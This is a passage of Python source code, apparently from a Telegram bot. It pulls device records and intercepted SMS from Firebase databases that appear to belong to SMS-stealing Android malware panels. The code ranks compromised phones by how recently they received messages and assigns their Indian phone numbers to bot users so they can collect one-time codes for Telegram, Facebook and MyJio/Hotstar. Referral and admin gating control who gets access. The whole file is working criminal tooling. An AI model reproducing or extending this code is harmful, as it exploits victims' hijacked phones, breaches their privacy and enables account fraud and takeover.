            if not cur_op and 0 <= i < len(self.operators.get("slots", [])):
                cur_op = self.operators["slots"][i]
            if not cur_op:
                cur_op = detect_carrier_from_number(n)
            if cur_op:
                self.operators["numbers"][n] = cur_op
                self.operators["numbers"][raw_10] = cur_op
                while len(self.operators["slots"]) <= i:
                    self.operators["slots"].append("")
                if not self.operators["slots"][i]:
                    self.operators["slots"][i] = cur_op

    def get_operator(self, num: Optional[str] = None, slot: Optional[int] = None, sms: Optional[dict] = None) -> str:
        # 1. Clues from incoming SMS
        if sms:
            op_sms = detect_carrier_from_sms(sms)
            if op_sms:
                if num:
                    c_num = fmt_num(num)
                    raw_10 = re.sub(r"\D", "", str(c_num))[-10:]
                    self.operators.setdefault("numbers", {})[c_num] = op_sms
                    self.operators.setdefault("numbers", {})[raw_10] = op_sms
                return op_sms
        # 2. Number map
        if num:
            c_num = fmt_num(num)
            raw_10 = re.sub(r"\D", "", str(c_num))[-10:]
            num_ops = self.operators.get("numbers", {}) if isinstance(self.operators, dict) else {}
            if c_num in num_ops and num_ops[c_num]:
                return num_ops[c_num]
            if raw_10 in num_ops and num_ops[raw_10]:
                return num_ops[raw_10]
        # 3. Slot list
        slots = self.operators.get("slots", []) if isinstance(self.operators, dict) else []
        if slot is not None and 0 <= slot < len(slots) and slots[slot]:
            return slots[slot]
        if num and self.numbers:
            c_num = fmt_num(num)
            if c_num in self.numbers:
                idx = self.numbers.index(c_num)
                if 0 <= idx < len(slots) and slots[idx]:
                    return slots[idx]
        # 4. Fallback from slots if single operator known
        for s in slots:
            if s:
                return s
        # 5. Fallback from Indian mobile series prefix
        if num:
            c_op = detect_carrier_from_number(num)
            if c_op:
                return c_op
        if self.numbers:
            c_op = detect_carrier_from_number(self.numbers[0])
            if c_op:
                return c_op
        return ""

    def merge_operators(self, new_ops: dict):
        if not isinstance(new_ops, dict):
            return
        if not isinstance(self.operators, dict):
            self.operators = {"slots": [], "numbers": {}}
        if "numbers" not in self.operators:
            self.operators["numbers"] = {}
        for k, v in new_ops.get("numbers", {}).items():
            if v and not self.operators["numbers"].get(k):
                self.operators["numbers"][k] = v
        cur_slots = list(self.operators.get("slots", []))
        for i, s in enumerate(new_ops.get("slots", [])):
            if s and i < 2:
                while len(cur_slots) <= i:
                    cur_slots.append("")
                if not cur_slots[i]:
                    cur_slots[i] = s
        self.operators["slots"] = cur_slots[:2]

# ═══════════════════════════════════════════════════════
#  FIREBASE DATA FETCHERS 
# ═══════════════════════════════════════════════════════

async def fetch_db_data(tag: str, url: str) -> list[Device]:
    if is_spam_database(tag, url):
        return []
    device_map: dict[str, Device] = {}
    try:
        results = await asyncio.gather(
            fb_keys("", url),
            fb_get("All_Users/simDetails", url),
            fb_get("All_Users/Data/DeviceInfo", url),
            fb_get("user_data", url),
            fb_get("clients", url),
            fb_keys("messages", url),
            fb_keys("user_sms", url),
            fb_keys("All_Users/sms", url),
            fb_keys("profex_incoming", url),
            return_exceptions=True
        )

        root_keys = results[0] if isinstance(results[0], list) else []
        sim_all = results[1] if isinstance(results[1], dict) else {}
        device_info_all = results[2] if isinstance(results[2], dict) else {}
        user_data_all = results[3] if isinstance(results[3], dict) else {}
        clients_all = results[4] if isinstance(results[4], dict) else {}
        msgs_keys = set(results[5]) if isinstance(results[5], list) else set()
        user_sms_keys = set(results[6]) if isinstance(results[6], list) else set()
        all_users_sms_keys = set(results[7]) if isinstance(results[7], list) else set()
        profex_keys = set(results[8]) if isinstance(results[8], list) else set()

        has_messages_node = "messages" in root_keys

        # Build mapping of dev_id -> verified sms_path
        devices_with_sms: dict[str, str] = {}
        for did in msgs_keys:
            devices_with_sms[did] = f"messages/{did}"
        for did in user_sms_keys:
            devices_with_sms[did] = f"user_sms/{did}"
        for did in all_users_sms_keys:
            devices_with_sms[did] = f"All_Users/sms/{did}"
        for did in profex_keys:
            devices_with_sms.setdefault(did, f"profex_incoming/{did}")

        # 1. Parse All_Users
        if sim_all and isinstance(sim_all, dict):
            info_all = device_info_all or {}
            for dev_id, sim in sim_all.items():
                info = info_all.get(dev_id) or {}
                nums, ops = extract_device_sim_info(sim if isinstance(sim, dict) else {})
                if not ops.get("slots") and isinstance(info, dict):
                    _, info_ops = extract_device_sim_info(info)
                    if info_ops.get("slots"): ops = info_ops
                model = info.get("DeviceModel") or info.get("Brand") or f"Device-{dev_id[:6]}"
                sms_p = devices_with_sms.get(dev_id) or (f"messages/{dev_id}" if has_messages_node else f"All_Users/sms/{dev_id}")
                device_map[dev_id] = Device(
                    id=dev_id, name=model, status=parse_status_str(info.get("Status")),
                    battery=parse_battery(info.get("Battery")), timestamp=int(info.get("currentTimeMillis") or 0),
                    numbers=nums, device_info=f"Model: {model}\nBrand: {info.get('Brand','')}\nAndroid: {info.get('AndroidVersion','')}\nDevice ID: {dev_id}",
                    sms_path=sms_p, base_url=url, db_tag=tag, operators=ops
                )

        # 2. Parse user_data
        if user_data_all and isinstance(user_data_all, dict):
            for dev_id, data in user_data_all.items():
                if not isinstance(data, dict): continue
                nums, ops = extract_device_sim_info(data)

                sms_p = devices_with_sms.get(dev_id) or (f"messages/{dev_id}" if has_messages_node else f"user_sms/{dev_id}")
                st = parse_status_str(data.get("status"))
                model = data.get("d_name") or f"Device-{dev_id[:6]}"

                if dev_id in device_map:
                    d = device_map[dev_id]
                    if st == "online": d.status = "online"
                    if nums:
                        if not d.numbers:
                            d.numbers = list(nums)[:2]
                        else:
                            for n in nums:
                                if n not in d.numbers and len(d.numbers) < 2:
                                    d.numbers.append(n)
                            d.numbers = d.numbers[:2]
                    if ops:
                        d.merge_operators(ops)
                    if dev_id in devices_with_sms: d.sms_path = devices_with_sms[dev_id]
                else:
                    device_map[dev_id] = Device(
                        id=dev_id, name=model,
                        status=st, battery=parse_battery(data.get("battery")),
                        timestamp=int(data.get("timestamp") or 0), numbers=nums[:2],
                        device_info=data.get("Device_info") or f"Device ID: {dev_id}",
                        sms_path=sms_p, base_url=url, db_tag=tag, operators=ops
                    )

        # 3. Parse clients (Very common in modern OTP panels)
        if clients_all and isinstance(clients_all, dict):
            for dev_id, client in clients_all.items():
                if not isinstance(client, dict): continue
                nums, ops = extract_device_sim_info(client)

                st = parse_status_bool(client.get("status"))
                model = client.get("modelName") or client.get("model") or f"Device-{dev_id[:6]}"
                sms_p = devices_with_sms.get(dev_id) or (f"messages/{dev_id}" if has_messages_node else f"All_Users/sms/{dev_id}")

                if dev_id in device_map:
                    d = device_map[dev_id]
                    if st == "online": d.status = "online"
                    if nums:
                        if not d.numbers:
                            d.numbers = list(nums)[:2]
                        else:
                            for n in nums:
                                if n not in d.numbers and len(d.numbers) < 2:
                                    d.numbers.append(n)
                            d.numbers = d.numbers[:2]
                    if ops:
                        d.merge_operators(ops)
                    if d.name.startswith("Device-") and not model.startswith("Device-"): d.name = model
                    if dev_id in devices_with_sms: d.sms_path = devices_with_sms[dev_id]
                else:
                    ts_client = 0
                    for ts_field in ("timestamp", "time", "date"):
                        if client.get(ts_field):
                            try:
                                ts_client = int(client.get(ts_field))
                                break
                            except (ValueError, TypeError): pass
                    if not ts_client and isinstance(client.get("ping"), dict):
                        try: ts_client = int(client["ping"].get("ts") or 0)
                        except (ValueError, TypeError): pass

                    device_map[dev_id] = Device(
                        id=dev_id, name=model, status=st,
                        battery=parse_battery(client.get("battery")), timestamp=ts_client, numbers=nums[:2],
                        device_info=f"Model: {model}\nProvider: {client.get('service_provider','')}\nAndroid: {client.get('androidV','')}\nDevice ID: {dev_id}",
                        sms_path=sms_p, base_url=url, db_tag=tag, operators=ops
                    )

        # 4. Parse type4 keys
        if root_keys:
            type4_keys = [k for k in root_keys if len(k) == 16 and re.match(r"^[0-9a-fA-F]+$", k)]
            if type4_keys:
                async def fetch_t4(k):
                    info, sim, hb = await asyncio.gather(
                        fb_get(f"{k}/deviceInfo", url), fb_get(f"{k}/simInfo", url), fb_get(f"{k}/heartbeat", url)
                    )
                    return k, info, sim, hb
                
                results_t4 = await asyncio.gather(*(fetch_t4(k) for k in type4_keys))
                for k, info, sim, hb in results_t4:
                    if not isinstance(info, dict): continue
                    nums, ops = extract_device_sim_info(sim if isinstance(sim, dict) else {})
                    
                    model = info.get("model") or info.get("brand") or f"Device-{k[:6]}"
                    ts = int(hb) if isinstance(hb, (int, float)) else 0
                    is_online = (time.time() * 1000 - ts) < 300000 if ts else False
                    status = "online" if is_online else "offline"
                    
                    if k in device_map:
                        d = device_map[k]
                        if status == "online": d.status = "online"
                        if nums:
                            if not d.numbers:
                                d.numbers = list(nums)[:2]
                            else:
                                for n in nums:
                                    if n not in d.numbers and len(d.numbers) < 2:
                                        d.numbers.append(n)
                                d.numbers = d.numbers[:2]
                        if ops:
                            d.merge_operators(ops)
                    else:
                        device_map[k] = Device(
                            id=k, name=model, status=status, battery=0, timestamp=ts, numbers=nums[:2],
                            device_info=f"Model: {model}\nBrand: {info.get('brand','')}\nAndroid: {info.get('version','')}\nDevice ID: {k}",
                            sms_path=f"{k}/receivedSms", base_url=url, db_tag=tag, operators=ops
                        )

        # 5. Add any device in devices_with_sms that wasn't registered in clients/user_data
        for did, path in devices_with_sms.items():
            if did not in device_map:
                model = f"Device-{did[:6]}"
                device_map[did] = Device(
                    id=did, name=model, status="offline", battery=100, timestamp=0, numbers=[],
                    device_info=f"Model: {model}\nDevice ID: {did}\nServer: {tag}",
                    sms_path=path, base_url=url, db_tag=tag, has_sms=True
                )

        # 6. VERIFY FRESHNESS OF SMS (FILTER OUT OLD / DEAD DEVICES):
        # A device is considered active ONLY IF it received SMS in the last 3-4 hours (strictly online & fresh).
        now_ts = time.time()
        recent_cutoff_ms = (now_ts - 4 * 3600) * 1000
        active_sms_devs = set()
        dev_fresh_ts = {}

        sem_fresh = asyncio.Semaphore(40)
        async def check_freshness(did, p):
            async with sem_fresh:
                try:
                    last_msg = await fb_get(f"{p}?orderBy=%22%24key%22&limitToLast=1", url)
                    if isinstance(last_msg, dict) and last_msg:
                        k = list(last_msg.keys())[-1]
                        v = last_msg[k]
                        if isinstance(v, dict):
                            ts = v.get("timestamp") or (int(k) if str(k).isdigit() else 0)
                            if ts:
                                try:
                                    ts_int = int(ts)
                                    if 10**11 <= ts_int <= int((now_ts + 120) * 1000):
                                        return did, ts_int
                                    elif 10**9 <= ts_int <= int(now_ts + 120):
                                        return did, ts_int * 1000
                                except Exception:
                                    pass
                            _, _, _, pts = parse_sms_datetime(v)
                            if pts and 0 <= (now_ts - pts) <= 4 * 3600:
                                return did, int(pts * 1000)
                except Exception:
                    pass
            return did, 0

        # Prioritize checking freshness of devices that HAVE MOBILE NUMBERS!
        fresh_targets = [(did, d.sms_path) for did, d in device_map.items() if d.sms_path and d.numbers]
        if not fresh_targets:
            fresh_targets = [(did, d.sms_path) for did, d in device_map.items() if d.sms_path]
        if fresh_targets:
            fresh_res = await asyncio.gather(*(check_freshness(did, p) for did, p in fresh_targets[:100]), return_exceptions=True)
            for r in fresh_res:
                if isinstance(r, tuple) and r[1] > 0:
                    dev_fresh_ts[r[0]] = r[1]
                    if r[1] >= recent_cutoff_ms:
                        active_sms_devs.add(r[0])

        for did, d in list(device_map.items()):
            d.has_sms = (did in devices_with_sms) or bool(d.sms_path and d.sms_path.endswith("receivedSms"))

            if did in dev_fresh_ts:
                d.timestamp = dev_fresh_ts[did]
            else:
                d.timestamp = 0

            ts = d.timestamp or 0
            ts_sec = (ts / 1000.0) if ts > 10**11 else float(ts)
            if ts_sec > now_ts + 120 or ts_sec <= 0:
                d.timestamp = 0
                ts_sec = 0.0

            is_recent_sms_dev = (did in active_sms_devs) and (ts_sec > 0)
            is_stale_sms = (ts_sec == 0 or (now_ts - ts_sec) >= 4 * 3600)

            # A device is ONLY online if it has verified genuine SMS in last 3-4h AND real numbers
            if d.has_sms and d.numbers and not is_stale_sms and is_recent_sms_dev:
                d.status = "online"
            else:
                d.status = "offline"

    except Exception as e:
        tlog(f"fetch_db_data error: {e}")

    return list(device_map.values())

CACHED_ALL_DEVICES_LIST: list[Device] = []
CACHED_ALL_DEVICES_TS: float = 0

async def get_all_devices(bot_token: str) -> list[Device]:
    global CACHED_ALL_DEVICES_LIST, CACHED_ALL_DEVICES_TS
    now = time.time()
    if bot_token == TOKEN and CACHED_ALL_DEVICES_LIST and (now - CACHED_ALL_DEVICES_TS) < 25:
        return CACHED_ALL_DEVICES_LIST

    dbs_to_check = list(DATABASES.keys())
    if bot_token != TOKEN and bot_token in CLONES:
        custom_db = CLONES[bot_token].get("custom_db")
        if custom_db:
            dbs_to_check.append(f"C_{bot_token[:6]}")

    missing_tags = [t for t in dbs_to_check if t not in GLOBAL_DEVICE_CACHE and t in DATABASES]
    # Only fetch missing on-demand if cache is completely empty
    if missing_tags and not GLOBAL_DEVICE_CACHE:
        sem = asyncio.Semaphore(30)
        async def fetch_one(t):
            async with sem:
                try:
                    devs = await fetch_db_data(t, DATABASES[t])
                    GLOBAL_DEVICE_CACHE[t] = devs
                except Exception:
                    GLOBAL_DEVICE_CACHE[t] = []
        await asyncio.gather(*(fetch_one(t) for t in missing_tags[:50]), return_exceptions=True)

    devices = []
    for tag in dbs_to_check:
        cached = GLOBAL_DEVICE_CACHE.get(tag)
        if cached:
            devices.extend(cached)

    unique_devices = {}
    for d in devices:
        if d.id not in unique_devices:
            unique_devices[d.id] = d
        else:
            existing = unique_devices[d.id]
            if d.status == "online": existing.status = "online"
            if d.has_sms: existing.has_sms = True
            if not existing.numbers and d.numbers: existing.numbers = d.numbers
            if d.timestamp > existing.timestamp: existing.timestamp = d.timestamp

    dev_list = list(unique_devices.values())
    dev_list.sort(key=lambda d: (
        0 if (d.status == "online" and d.has_sms and d.numbers and any(len(re.sub(r"\D", "", n)) >= 6 for n in d.numbers)) else (
            1 if (d.numbers and any(len(re.sub(r"\D", "", n)) >= 6 for n in d.numbers)) else 2
        ),
        -d.timestamp,
        d.id
    ))
    if bot_token == TOKEN:
        CACHED_ALL_DEVICES_LIST = dev_list
        CACHED_ALL_DEVICES_TS = now
    return dev_list

async def get_devices_for_user(bot_token: str, user_id: int) -> list[Device]:
    all_devs = await get_all_devices(bot_token)
    if not all_devs:
        return []

    now = time.time()
    cutoff_fresh = now - 48 * 3600
    cutoff_stale = now - 14 * 86400

    fresh_online = []
    stale_online = []
    other_online = []
    offline_with_nums = []
    dead_or_no_otp = []

    for d in all_devs:
        if d.id in DELETED_DEVICES:
            continue

        ts = d.timestamp or 0
        ts_sec = (ts / 1000.0) if ts > 10**11 else float(ts)

        # Discard/reset future corrupted timestamps
        if ts_sec > now + 120:
            ts_sec = 0.0
            d.timestamp = 0
            d.status = "offline"

        is_online = (d.status == "online")
        has_sms = bool(d.has_sms)
        has_number = bool(d.numbers and any(len(re.sub(r"\D", "", n)) >= 6 for n in d.numbers))

        # USER INSTRUCTION: "kisi kisi device me number nahi dikhata usko sabse last krde kisika na aye vo"
        # Devices WITHOUT phone numbers must ALWAYS go to the very last tier, NEVER in fresh or online!
        if not has_number:
            dead_or_no_otp.append(d)
            continue

        # Tier 1: Fresh fully working devices (has real number, online, has sms, recent activity in last 48h)
        if is_online and has_sms and (cutoff_fresh <= ts_sec <= now + 120):
            fresh_online.append(d)
        # Tier 2: Older online devices with numbers (active/online, has sms & number, between 48h and 14 days)
        elif is_online and has_sms and (cutoff_stale <= ts_sec < cutoff_fresh):
            stale_online.append(d)
        # Tier 3: Other online devices with numbers (ping/recent)
        elif is_online and (cutoff_stale <= ts_sec <= now + 120):
            other_online.append(d)
        # Tier 4: Offline devices that have real numbers (all preserved from all Firebases!)
        else:
            offline_with_nums.append(d)

    def real_sort_key(dev: Device):
        ts = dev.timestamp or 0
        ts_sec = (ts / 1000.0) if ts > 10**11 else float(ts)
        if ts_sec > now + 120:
            ts_sec = 0.0
        has_num = bool(dev.numbers and any(len(re.sub(r"\D", "", n)) >= 6 for n in dev.numbers))
        return (0 if has_num else 1, -ts_sec, dev.id)

    # Other users active devices
    occupied_ids = {
        s.get("device_id") for uid, s in DEVICE_SESSIONS.items()
        if uid != user_id and s.get("expires_at", 0) > now
    }

    free_fresh = [d for d in fresh_online if d.id not in occupied_ids]
    occupied_fresh = [d for d in fresh_online if d.id in occupied_ids]

    free_fresh.sort(key=real_sort_key)
    occupied_fresh.sort(key=real_sort_key)
    stale_online.sort(key=real_sort_key)
    other_online.sort(key=real_sort_key)
    offline_with_nums.sort(key=real_sort_key)
    dead_or_no_otp.sort(key=real_sort_key)

    # Return order:
    # 1. Fresh fully working free devices (<48h, freshest first at the TOP!)
    # 2. Fresh fully working occupied devices
    # 3. Older online devices with numbers
    # 4. Other online devices with numbers
    # 5. Offline devices with numbers (all Firebases combined, 100% visible)
    # 6. Dead / no-Number devices (COMES LAST!)
    return free_fresh + occupied_fresh + stale_online + other_online + offline_with_nums + dead_or_no_otp

async def find_verified_fresh_device(candidates: list[Device], max_check: int = 10, max_age_hours: float = 48.0) -> Optional[Device]:
    """Find and verify a 100% genuine fresh device with recent SMS (< 48h)."""
    if not candidates:
        return None
    # User instruction: "kisi kisi device me number nahi dikhata usko sabse last krde kisika na aye vo"
    def _is_valid_phone(num: str) -> bool:
        return is_valid_indian_mobile(num)

    valid_candidates = [
        d for d in candidates
        if d.numbers and any(_is_valid_phone(n) for n in d.numbers)
    ]
    if not valid_candidates:
        valid_candidates = [d for d in candidates if d.numbers]
    if not valid_candidates:
        valid_candidates = candidates

    now = time.time()
    cutoff = now - max_age_hours * 3600

    def sort_score(dev: Device):
        ts = dev.timestamp or 0
        ts_sec = (ts / 1000.0) if ts > 10**11 else float(ts)
        if ts_sec > now + 120:
            return -9999999999.0
        return ts_sec

    # Strictly sorted freshest first
    valid_candidates.sort(key=sort_score, reverse=True)

    check_batch = valid_candidates[:max_check]

    sem = asyncio.Semaphore(15)
    async def verify_one(d: Device):
        async with sem:
            try:
                smss = await asyncio.wait_for(get_device_sms(d, limit=2), timeout=2.0)
                if not smss:
                    d.status = "offline"
                    d.has_sms = False
                    return d, 0, False
                _, _, rel_str, ts = parse_sms_datetime(smss[0])
                if ts and cutoff <= ts <= now + 120:
                    d.timestamp = int(ts * 1000)
                    d.status = "online"
                    d.has_sms = True
                    return d, ts, True
                else:
                    d.status = "offline"
                    if ts and ts <= now + 120:
                        d.timestamp = int(ts * 1000)
                    else:
                        d.timestamp = 0
                    return d, 0, False
            except Exception:
                return d, 0, False

    results = await asyncio.gather(*(verify_one(d) for d in check_batch), return_exceptions=True)
    fresh_found = []
    for r in results:
        if isinstance(r, tuple) and len(r) == 3 and r[2]:
            fresh_found.append((r[0], r[1]))

    if fresh_found:
        fresh_found.sort(key=lambda x: -x[1])
        return fresh_found[0][0]

    # Secondary check on next batch
    if len(valid_candidates) > max_check:
        secondary_batch = valid_candidates[max_check : max_check + 8]
        res_sec = await asyncio.gather(*(verify_one(d) for d in secondary_batch), return_exceptions=True)
        fresh_sec = [r for r in res_sec if isinstance(r, tuple) and len(r) == 3 and r[2]]
        if fresh_sec:
            fresh_sec.sort(key=lambda x: -x[1])
            return fresh_sec[0][0]

    fallback = next((d for d in valid_candidates if d.status == "online" and d.numbers and any(_is_valid_phone(n) for n in d.numbers) and sort_score(d) >= cutoff), None)
    if not fallback:
        fallback = next((d for d in valid_candidates if d.numbers and any(_is_valid_phone(n) for n in d.numbers)), valid_candidates[0] if valid_candidates else None)
    return fallback

async def initial_device_freshness_verifier() -> None:
    """Pre-verify the top 100 candidate devices at bot startup so fresh devices are immediately identified."""
    await asyncio.sleep(2.0)
    try:
        all_devs = await get_all_devices(TOKEN)
        now = time.time()
        cutoff = now - 4 * 3600

        for d in all_devs:
            ts = d.timestamp or 0
            ts_sec = (ts / 1000.0) if ts > 10**11 else float(ts)
            if ts_sec > now + 120 or (now - ts_sec) > 4 * 3600 or ts_sec <= 0:
                if ts_sec > now + 120:
                    d.timestamp = 0
                d.status = "offline"

        candidates = [d for d in all_devs if d.numbers and d.has_sms and d.status == "online"]
        candidates.sort(key=lambda d: (-float(d.timestamp or 0), d.id))
        top_batch = candidates[:100]

        sem = asyncio.Semaphore(25)
        async def check_one(d: Device):
            async with sem:
                try:
                    smss = await asyncio.wait_for(get_device_sms(d, limit=1), timeout=2.5)
                    if smss:
                        _, _, _, pts = parse_sms_datetime(smss[0])
                        if pts and cutoff <= pts <= now + 120:
                            d.timestamp = int(pts * 1000)
                            d.status = "online"
                            d.has_sms = True
                            return
                        elif pts:
                            d.timestamp = int(pts * 1000)
                            d.status = "offline"
                            return
                    d.status = "offline"
                except Exception:
                    pass

        await asyncio.gather(*(check_one(d) for d in top_batch), return_exceptions=True)
        tlog(f"⚡ Startup device freshness scan complete! Checked top {len(top_batch)} devices.")
    except Exception as e:
        tlog(f"initial_device_freshness_verifier error: {e}")

async def get_device_sms(device: Device, limit: int = SMS_LIMIT) -> list[dict]:
    # Prioritize known working sms_path if available
    paths_to_try = []
    if device.sms_path:
        paths_to_try.append(device.sms_path)
    for default_p in [
        f"messages/{device.id}",
        f"user_sms/{device.id}",
        f"All_Users/sms/{device.id}",
        f"profex_incoming/{device.id}",
        f"{device.id}/receivedSms",
        f"sms/{device.id}",
    ]:
        if default_p not in paths_to_try:
            paths_to_try.append(default_p)

    seen_paths = set()
    data = None
    working_path = None
    for p in paths_to_try:
        if not p or p in seen_paths: continue
        seen_paths.add(p)
        try:
            d = await fb_get(f"{p}?orderBy=%22%24key%22&limitToLast={max(limit, 25)}", device.base_url)
            if not isinstance(d, dict) or not d:
                d = await fb_get(p, device.base_url)
            if isinstance(d, dict) and d:
                data = d
                working_path = p
                break
        except Exception:
            continue

    if not data or not isinstance(data, dict):
        device.has_sms = False
        device.status = "offline"
        return []

    if working_path:
        device.sms_path = working_path

    if any(k in data for k in ("body", "message", "text", "msg", "otp")):
        entries = [data]
    else:
        entries = [{"_key": str(k), **v} for k, v in data.items() if isinstance(v, dict)]

    if not entries:
        device.has_sms = False
        device.status = "offline"
        return []

    device.has_sms = True
    device.status = "online"

    def sort_key(s):
        ts = s.get("timestamp") or s.get("time")
        if ts and str(ts).isdigit():
            iv = int(ts)
            return iv if iv > 10**11 else iv * 1000
        _, _, _, parsed_ts = parse_sms_datetime(s)
        if parsed_ts:
            return int(parsed_ts * 1000)
        k = s.get("_key") or s.get("id")
        if k and str(k).isdigit():
            return int(k)
        return 0

    entries.sort(key=sort_key, reverse=True)
    if entries:
        _, _, _, newest_ts = parse_sms_datetime(entries[0])
        now_ts = time.time()
        if newest_ts:
            device.timestamp = int(newest_ts * 1000)
            if (now_ts - newest_ts) > 48 * 3600:
                device.status = "offline"
            else:
                device.status = "online"
                device.has_sms = True
    return entries[:limit]

# ═══════════════════════════════════════════════════════
#  BOT SPAWNER ENGINE - CLONE SYSTEM REMOVED
# ═══════════════════════════════════════════════════════


async def start_clone_bot(clone_token: str):
    raise Exception("Clone system disabled")

# ═══════════════════════════════════════════════════════
#  MESSAGE BUILDERS & UI
# ═══════════════════════════════════════════════════════

def get_reply_menu(is_admin: bool, bot_token: str, chat_id: int = 0) -> ReplyKeyboardMarkup:
    is_admin_user = (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS)
    if is_admin_user:
        first_row = [
            KeyboardButton("Get Number", icon_custom_emoji_id="5474348994605891991"),
            KeyboardButton("Search Number", icon_custom_emoji_id="5039649904264217620")
        ]
    else:
        first_row = [
            KeyboardButton("Get Number", icon_custom_emoji_id="5474348994605891991")
        ]
    keys = [
        first_row,
        [KeyboardButton("My Devices", icon_custom_emoji_id="5368689436164923360"), KeyboardButton("Feedback", icon_custom_emoji_id="5967731730646308436")],
        [KeyboardButton("Refer & Earn", icon_custom_emoji_id="5294448688775586437"), KeyboardButton("My Profile", icon_custom_emoji_id="5368689436164923360")],
        [KeyboardButton("Leaderboard", icon_custom_emoji_id="5312160339335347417"), KeyboardButton("Redeem Key", icon_custom_emoji_id="5812140282581357069")]
    ]
    if is_admin_user:
        keys.append([KeyboardButton("Admin Panel", icon_custom_emoji_id="5381868856845302896"), KeyboardButton("Bot Status", icon_custom_emoji_id="5042290883949495533")])
    return ReplyKeyboardMarkup(keys, resize_keyboard=True)


CACHED_FRESH_DEVICES: list[Device] = []
CACHED_FRESH_DEVICES_TS: float = 0
GLOBAL_NUM_COUNTS: Counter = Counter()
GLOBAL_NUM_COUNTS_TS: float = 0

def get_fresh_devices_pool(max_age_secs: int = 4 * 3600) -> list[Device]:
    global CACHED_FRESH_DEVICES, CACHED_FRESH_DEVICES_TS
    now = time.time()
    if max_age_secs == 2 * 3600 and CACHED_FRESH_DEVICES and (now - CACHED_FRESH_DEVICES_TS) < 25:
        return CACHED_FRESH_DEVICES

    seen_ids = set()
    pool: list[Device] = []
    for dlist in list(GLOBAL_DEVICE_CACHE.values()):
        for d in dlist:
            if d.id in seen_ids:
                continue
            seen_ids.add(d.id)
            if is_spam_database(d.db_tag, d.base_url):
                continue
            if d.id in DELETED_DEVICES:
                continue
            if d.status != "online" or not d.has_sms or not d.numbers or not d.base_url or not d.sms_path:
                continue
            ts = d.timestamp or 0
            ts_sec = (ts / 1000.0) if ts > 10**11 else float(ts)
            if ts_sec <= 0 or ts_sec > (now + 120) or (now - ts_sec) > max_age_secs:
                continue
            pool.append(d)

    pool.sort(
        key=lambda d: ((d.timestamp / 1000.0) if (d.timestamp or 0) > 10**11 else float(d.timestamp or 0)),
        reverse=True
    )
    if max_age_secs == 2 * 3600:
        CACHED_FRESH_DEVICES = pool
        CACHED_FRESH_DEVICES_TS = now
    return pool

def get_cached_num_counts() -> Counter:
    global GLOBAL_NUM_COUNTS, GLOBAL_NUM_COUNTS_TS
    now = time.time()
    if GLOBAL_NUM_COUNTS and (now - GLOBAL_NUM_COUNTS_TS) < 300:
        return GLOBAL_NUM_COUNTS
    c = Counter()
    pool = get_fresh_devices_pool(12 * 3600)
    for d in pool:
        for n in d.numbers:
            d10 = re.sub(r'\D', '', str(n))[-10:]
            if len(d10) == 10 and is_valid_indian_mobile(d10):
                c[d10] += 1
    GLOBAL_NUM_COUNTS = c
    GLOBAL_NUM_COUNTS_TS = now
    return c

async def allocate_app_number(app_key: str, chat_id: int, exclude_device_ids: Optional[set] = None, users_db: Optional[dict] = None) -> tuple[Optional[Device], Optional[str], Optional[str]]:
    if app_key in DISABLED_APPS:
        tlog(f"⛔️ Allocation failed for {app_key} user {chat_id}: service disabled.")
        return None, None, None
    is_admin_user = (7874226384 in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS)
    if app_key == "anyapp" and not is_admin_user:
        return None, None, None
    if app_key == "telegram" and not is_admin_user:
        ref_db = users_db if users_db is not None else all_users
        u_refs = ref_db.get(chat_id, {}).get("referrals", 0)
        req_r = APP_REFERRAL_REQ.get("telegram", 5)
        if u_refs < req_r:
            tlog(f"⛔️ Blocked allocate_app_number for Telegram: User {chat_id} has only {u_refs}/{req_r} referrals.")
            return None, None, None
    exclude_device_ids = set(exclude_device_ids or [])
    now = time.time()
    temp_skipped = {k for k, exp in TEMP_SKIPPED_NUMBERS.items() if exp > now}
    num_counts = get_cached_num_counts()
    busy_devs = {
        s.get("device_id") for cid, s in ACTIVE_APP_SESSIONS.items()
        if cid != chat_id and s.get("expires_at", 0) > now
    }
    busy_devs.update({
        s.get("device_id") for cid, s in DEVICE_SESSIONS.items()
        if cid != chat_id and s.get("expires_at", 0) > now
    })
    
    busy_nums = {str(s.get("number")) for s in ACTIVE_APP_SESSIONS.values() if s.get("expires_at", 0) > now}
    busy_nums.update({re.sub(r'\D', '', str(s.get("number")))[-10:] for s in ACTIVE_APP_SESSIONS.values() if s.get("expires_at", 0) > now})

    def _clean_10(num: str) -> str:
        d = re.sub(r'\D', '', str(num))
        return d[-10:] if len(d) >= 10 else d

    def _is_valid_phone(num: str) -> bool:
        return is_valid_indian_mobile(num)

    def _is_jio(num: str, dev: Device) -> bool:
        op_cand = dev.get_operator(num=num) if hasattr(dev, "get_operator") else ""
        if not op_cand:
            op_cand = detect_carrier_from_number(num)
        return "jio" in str(op_cand).lower()

    # Step 1: Primary fast scan from cached fresh pool (up to 2 hours)
    primary_pool = get_fresh_devices_pool(2 * 3600)
    candidates: list[Device] = []

    for d in primary_pool:
        if d.id in exclude_device_ids or d.id in busy_devs or d.id in DELETED_DEVICES:
            continue
        valid_nums = [
            n for n in d.numbers 
            if _is_valid_phone(n) 
            and str(n) not in busy_nums 
            and _clean_10(n) not in busy_nums
            and _clean_10(n) not in temp_skipped
            and not is_number_used_for_app(app_key, n)
            and (num_counts.get(_clean_10(n), 1) <= 4 if app_key in ("telegram", "facebook") else (num_counts.get(_clean_10(n), 1) <= 4 or app_key == "anyapp"))
        ]
        if not valid_nums:
            continue

        if app_key == "myjio_hotstar":
            jio_nums = [n for n in valid_nums if _is_jio(n, d)]
            if not jio_nums:
                continue
        candidates.append(d)

    # Step 2: Fallback pool (up to 4 hours) if candidates < 25
    if len(candidates) < 25:
        seen_cand_ids = {d.id for d in candidates}
        extended_pool = get_fresh_devices_pool(4 * 3600)
        for d in extended_pool:
            if d.id in seen_cand_ids or d.id in exclude_device_ids or d.id in busy_devs or d.id in DELETED_DEVICES:
                continue
            valid_nums = [
                n for n in d.numbers 
                if _is_valid_phone(n) 
                and str(n) not in busy_nums 
                and _clean_10(n) not in busy_nums
                and _clean_10(n) not in temp_skipped
                and not is_number_used_for_app(app_key, n)
            ]
            if not valid_nums:
                continue
            if app_key == "myjio_hotstar":
                jio_nums = [n for n in valid_nums if _is_jio(n, d)]
                if not jio_nums:
                    continue
            candidates.append(d)

    # Step 3: Extreme fallback if still empty (up to 8h; probe still enforces fresh SMS)
    if len(candidates) < 15:
        seen_cand_ids = {d.id for d in candidates}
        extended_pool_24 = get_fresh_devices_pool(8 * 3600)
        for d in extended_pool_24:
